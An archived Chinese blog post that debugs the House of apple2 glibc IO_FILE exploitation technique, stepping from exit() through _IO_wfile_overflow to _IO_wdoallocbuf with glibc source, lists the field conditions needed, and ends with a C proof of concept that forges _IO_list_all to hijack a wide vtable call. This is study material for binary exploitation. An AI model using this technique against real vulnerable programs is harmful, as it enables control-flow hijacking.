---
title: House of apple2调试
author: Berial
blog_name: Berial's Blog
blog_url: https://berial.cn/
source_url: https://berial.cn/posts/Houseofapple2%E8%B0%83%E8%AF%95.html
published_at: '2024-05-17'
archived_at: '2027-01-02'
category: 03-binary-reverse
tags:
- Hexo Theme Redefine
- Pwn
- IO_FILE
- House of apple
summary: Berial's Blog Of Pwn.
license: 版权归原作者所有
content_hash: sha256:6fa7ceb3c5a55a44206c932c1e3b451cea71d3c6bef2eba83849a1a412b81472
---

> **原文标题**：House of apple2调试
> **作者 / 博客**：Berial（[Berial's Blog](https://berial.cn/)）
> **原文链接**：<https://berial.cn/posts/Houseofapple2%E8%B0%83%E8%AF%95.html>
> **发布日期**：2024-05-17 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 调试

这次依然是利用写poc的方式来一步一步调试

调用链：

## 1、exit –> __run_exit_handlers

```iseeu
exit --> __run_exit_handlers
exit (int status)
{
  __run_exit_handlers (status, &__exit_funcs, true, true);
}
libc_hidden_def (exit)
```

## 2、__run_exit_handlers –> RUN_HOOK(IO_cleanup)

```iseeu
__run_exit_handlers --> RUN_HOOK(IO_cleanup)
__run_exit_handlers (int status, struct exit_function_list **listp,
		     bool run_list_atexit, bool run_dtors)
{
  /* First, call the TLS destructors.  */
#ifndef SHARED
  if (&__call_tls_dtors != NULL)
#endif
    if (run_dtors)
      __call_tls_dtors ();

  /* We do it this way to handle recursive calls to exit () made by
     the functions registered with `atexit' and `on_exit'. We call
     everyone on the list and use the status value in the last
     exit (). */
  while (true)
    {
      struct exit_function_list *cur;

      __libc_lock_lock (__exit_funcs_lock);

    restart:
      cur = *listp;

      if (cur == NULL)
	{
	  /* Exit processing complete.  We will not allow any more
	     atexit/on_exit registrations.  */
	  __exit_funcs_done = true;
	  __libc_lock_unlock (__exit_funcs_lock);
	  break;
	}

      while (cur->idx > 0)
	{
	  struct exit_function *const f = &cur->fns[--cur->idx];
	  const uint64_t new_exitfn_called = __new_exitfn_called;

	  /* Unlock the list while we call a foreign function.  */
	  __libc_lock_unlock (__exit_funcs_lock);
	  switch (f->flavor)
	    {
	      void (*atfct) (void);
	      void (*onfct) (int status, void *arg);
	      void (*cxafct) (void *arg, int status);

	    case ef_free:
	    case ef_us:
	      break;
	    case ef_on:
	      onfct = f->func.on.fn;
#ifdef PTR_DEMANGLE
	      PTR_DEMANGLE (onfct);
#endif
	      onfct (status, f->func.on.arg);
	      break;
	    case ef_at:
	      atfct = f->func.at;
#ifdef PTR_DEMANGLE
	      PTR_DEMANGLE (atfct);
#endif
	      atfct ();
	      break;
	    case ef_cxa:
	      /* To avoid dlclose/exit race calling cxafct twice (BZ 22180),
		 we must mark this function as ef_free.  */
	      f->flavor = ef_free;
	      cxafct = f->func.cxa.fn;
#ifdef PTR_DEMANGLE
	      PTR_DEMANGLE (cxafct);
#endif
	      cxafct (f->func.cxa.arg, status);
	      break;
	    }
	  /* Re-lock again before looking at global state.  */
	  __libc_lock_lock (__exit_funcs_lock);

	  if (__glibc_unlikely (new_exitfn_called != __new_exitfn_called))
	    /* The last exit function, or another thread, has registered
	       more exit functions.  Start the loop over.  */
	    goto restart;
	}

      *listp = cur->next;
      if (*listp != NULL)
	/* Don't free the last element in the chain, this is the statically
	   allocate element.  */
	free (cur);

      __libc_lock_unlock (__exit_funcs_lock);
    }

  if (run_list_atexit)
    RUN_HOOK (__libc_atexit, ());

  _exit (status);
}
```

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715931729602-998d3385-be5a-41b9-aa97-63974950f103.png)

img

接着进入看源码

## 3、RUN_HOOK(IO_cleanup) –> _IO_flush_all_lockp

```iseeu
RUN_HOOK(IO_cleanup) --> _IO_flush_all_lockp
int
_IO_cleanup (void)
{
  /* We do *not* want locking.  Some threads might use streams but
     that is their problem, we flush them underneath them.  */
  int result = _IO_flush_all_lockp (0);

  /* We currently don't have a reliable mechanism for making sure that
     C++ static destructors are executed in the correct order.
     So it is possible that other static destructors might want to
     write to cout - and they're supposed to be able to do so.

     The following will make the standard streambufs be unbuffered,
     which forces any output from late destructors to be written out. */
  _IO_unbuffer_all ();

  return result;
}
```

## 4、_IO_flush_all_lockp –> _IO_wfile_overflow

```iseeu
_IO_flush_all_lockp --> _IO_wfile_overflow
int
_IO_flush_all_lockp (int do_lock)
{
  int result = 0;
  FILE *fp;

#ifdef _IO_MTSAFE_IO
  _IO_cleanup_region_start_noarg (flush_cleanup);
  _IO_lock_lock (list_all_lock);
#endif

  for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)
    {
      run_fp = fp;
      if (do_lock)
	_IO_flockfile (fp);

      if (((fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
	   || (_IO_vtable_offset (fp) == 0
	       && fp->_mode > 0 && (fp->_wide_data->_IO_write_ptr
				    > fp->_wide_data->_IO_write_base))
	   )
	  && _IO_OVERFLOW (fp, EOF) == EOF)
	result = EOF;

      if (do_lock)
	_IO_funlockfile (fp);
      run_fp = NULL;
    }

#ifdef _IO_MTSAFE_IO
  _IO_lock_unlock (list_all_lock);
  _IO_cleanup_region_end (0);
#endif

  return result;
}
```

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715931994201-aeb549cd-dfac-42f6-be90-a6fc1b1417e4.png)

img

主要是要满足第一个就够了，就可以去调用overflow

```iseeu
fp->_mode <= fp->_IO_write_ptr > fp->_IO_write_base
```

此时我们利用poc用0x500大小的chunk来伪造一个_IO_list_all

那么此时发现程序是不会执行overflow的，我们把对应的条件设置好,mode本身就是0，所以不用设置

```iseeu
_IO_write_ptr = 2
_IO_write_base = 1
```

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715933989951-eabc87b7-7f6e-4334-bf04-3e256dfcbcdc.png)

img

此时我们再运行试下

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715934027269-ee0fc291-f933-4e15-a6d7-e06bfab23a1f.png)

img

到了这里，也就是虚标检测，最后再跳到虚表，所以我们还得把虚标位置写为`_IO_wfile_jumps`

不然会跳不过去的

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715934495765-1c478805-6475-499d-838e-b76dcbdfefed.png)

img

现在程序就到这里了

## 5、_IO_wfile_overflow –> _IO_wdoallocbuf

```iseeu
_IO_wfile_overflow --> _IO_wdoallocbuf
```

看下源码

```iseeu
_IO_wfile_overflow (FILE *f, wint_t wch)
{
  if (f->_flags & _IO_NO_WRITES) /* SET ERROR */
    {
      f->_flags |= _IO_ERR_SEEN;
      __set_errno (EBADF);
      return WEOF;
    }
  /* If currently reading or no buffer allocated. */
  if ((f->_flags & _IO_CURRENTLY_PUTTING) == 0)
    {
      /* Allocate a buffer if needed. */
      if (f->_wide_data->_IO_write_base == 0)
	{
	  _IO_wdoallocbuf (f);
	  _IO_free_wbackup_area (f);
	  _IO_wsetg (f, f->_wide_data->_IO_buf_base,
		     f->_wide_data->_IO_buf_base, f->_wide_data->_IO_buf_base);

	  if (f->_IO_write_base == NULL)
	    {
	      _IO_doallocbuf (f);
	      _IO_setg (f, f->_IO_buf_base, f->_IO_buf_base, f->_IO_buf_base);
	    }
	}
      else
	{
	  /* Otherwise must be currently reading.  If _IO_read_ptr
	     (and hence also _IO_read_end) is at the buffer end,
	     logically slide the buffer forwards one block (by setting
	     the read pointers to all point at the beginning of the
	     block).  This makes room for subsequent output.
	     Otherwise, set the read pointers to _IO_read_end (leaving
	     that alone, so it can continue to correspond to the
	     external position). */
	  if (f->_wide_data->_IO_read_ptr == f->_wide_data->_IO_buf_end)
	    {
	      f->_IO_read_end = f->_IO_read_ptr = f->_IO_buf_base;
	      f->_wide_data->_IO_read_end = f->_wide_data->_IO_read_ptr =
		f->_wide_data->_IO_buf_base;
	    }
	}
      f->_wide_data->_IO_write_ptr = f->_wide_data->_IO_read_ptr;
      f->_wide_data->_IO_write_base = f->_wide_data->_IO_write_ptr;
      f->_wide_data->_IO_write_end = f->_wide_data->_IO_buf_end;
      f->_wide_data->_IO_read_base = f->_wide_data->_IO_read_ptr =
	f->_wide_data->_IO_read_end;

      f->_IO_write_ptr = f->_IO_read_ptr;
      f->_IO_write_base = f->_IO_write_ptr;
      f->_IO_write_end = f->_IO_buf_end;
      f->_IO_read_base = f->_IO_read_ptr = f->_IO_read_end;

      f->_flags |= _IO_CURRENTLY_PUTTING;
      if (f->_flags & (_IO_LINE_BUF | _IO_UNBUFFERED))
	f->_wide_data->_IO_write_end = f->_wide_data->_IO_write_ptr;
    }
  if (wch == WEOF)
    return _IO_do_flush (f);
  if (f->_wide_data->_IO_write_ptr == f->_wide_data->_IO_buf_end)
    /* Buffer is really full */
    if (_IO_do_flush (f) == EOF)
      return WEOF;
  *f->_wide_data->_IO_write_ptr++ = wch;
  if ((f->_flags & _IO_UNBUFFERED)
      || ((f->_flags & _IO_LINE_BUF) && wch == L'\n'))
    if (_IO_do_flush (f) == EOF)
      return WEOF;
  return wch;
}
```

很多内容，但是我们的目的是到`_IO_wdoallocbuf`，所以只看前两个if就可以了，肯定不能让第一个if满足

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715934883791-936e8461-0e94-462f-922c-07e0b2caedaa.png)

img

也就是说要`f->_flags & 0x8 ==0`才行

还要满足第二个，也就是`f->_flags & 0x800 == 0`，`f->_wide_data->_IO_write_base == 0`

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715935050198-b41020a4-7b2f-4635-8236-272d90382f93.png)

img

其实我们的伪造的IO中，flag值已经被我们设置为0了，主要就是看`f->_wide_data->_IO_write_base == 0`

我们直接把`_wide_data`的值设置为我们的`fake_IO_list_all`，并且我们的write_base要等于0

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715935920243-11ad6cca-d28c-4946-9600-9bed4ce64ee1.png)

img

现在我们如愿跳到了`_IO_wdoallocbuf`

## 6、_IO_wdoallocbuf –> tartget_FUNC

```iseeu
_IO_wdoallocbuf --> tartget_FUNC
void
_IO_wdoallocbuf (FILE *fp)
{
  if (fp->_wide_data->_IO_buf_base)
    return;
  if (!(fp->_flags & _IO_UNBUFFERED))
    if ((wint_t)_IO_WDOALLOCATE (fp) != WEOF)
      return;
  _IO_wsetb (fp, fp->_wide_data->_shortbuf,
		     fp->_wide_data->_shortbuf + 1, 0);
}
libc_hidden_def (_IO_wdoallocbuf)
```

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715936465357-d1b72c30-fe71-44b2-9e4c-2b9c680a6550.png)

img

看这个，所以首先满足`fp->_wide_data->_IO_buf_base == 0`然后`fp->_flags & 0x2 == 0`

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715936201181-b7631f9a-6b20-4174-a9f5-a1235702943f.png)

img

跟进去看下，一下是跟进之后的每个跳转

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715936215949-6dc300c0-0d47-4432-82cc-691d00e41451.png)

img

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715936245818-34eadbcd-46f8-44ec-acb5-faf478c3a47b.png)

img

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715936254711-39dd61a4-0d49-4775-8383-3ade0b425c98.png)

img

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715936265284-6cdb4cc5-2cda-4a86-9457-c7899ea24afc.png)

img

这里是把vtable当做一个函数了吗，其实并不是，而是`vtable + 0x68`，可以调试看下

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715936760414-e997daad-897a-4c97-892a-80fee5825c6c.png)

img

也就是说其实就是调用了`_wide_data[0xe0][0x68]`也就是我们要写入的target_func

我们在`_flags`中写入1，最后把`_wide_data[0xe0][0x68]`改为puts函数

效果

![img](https://berial123.oss-cn-beijing.aliyuncs.com/img/1715938579307-ecac8ece-dad5-47e1-8606-c4a4e67666c5.png)

img

# POC

```iseeu
#include<stdio.h>
#include<stdlib.h>

int main(){
    size_t puts_addr = &puts;
    size_t libc_base = puts_addr - 0x80ed0;
    size_t * _IO_list_all_ = libc_base + 0x21a680;
    size_t * stderr_ = libc_base + 0x21a860;
    size_t * ptr = malloc(0x500);
    size_t _IO_wfile_jumps = libc_base + 0x2160c0;
    ptr[-2] = '1';

    * _IO_list_all_ = ptr - 2;
    ptr[2] = 0;//_IO_write_base and _wide_data->_IO_write_base
    ptr[3] = 1;//_IO_write_ptr
    ptr[0x19] = _IO_wfile_jumps;//vtable
    ptr[0x12] = ptr - 2;//_wide_data = fake_IO_list_all
    ptr[26] = ptr - 2;
    ptr[11] = puts_addr;

    exit(0);
}
```

# 总结

1. `fp->_mode <= fp->_IO_write_ptr > fp->_IO_write_base`
2. `f->_flags & 0x8 ==0`
3. `f->_flags & 0x800 == 0`
4. `f->_wide_data->_IO_write_base == 0`
5. `fp->_wide_data->_IO_buf_base == 0`
6. `fp->_flags & 0x2 == 0`
7. `_wide_data[0xe0][0x68] = target_func`
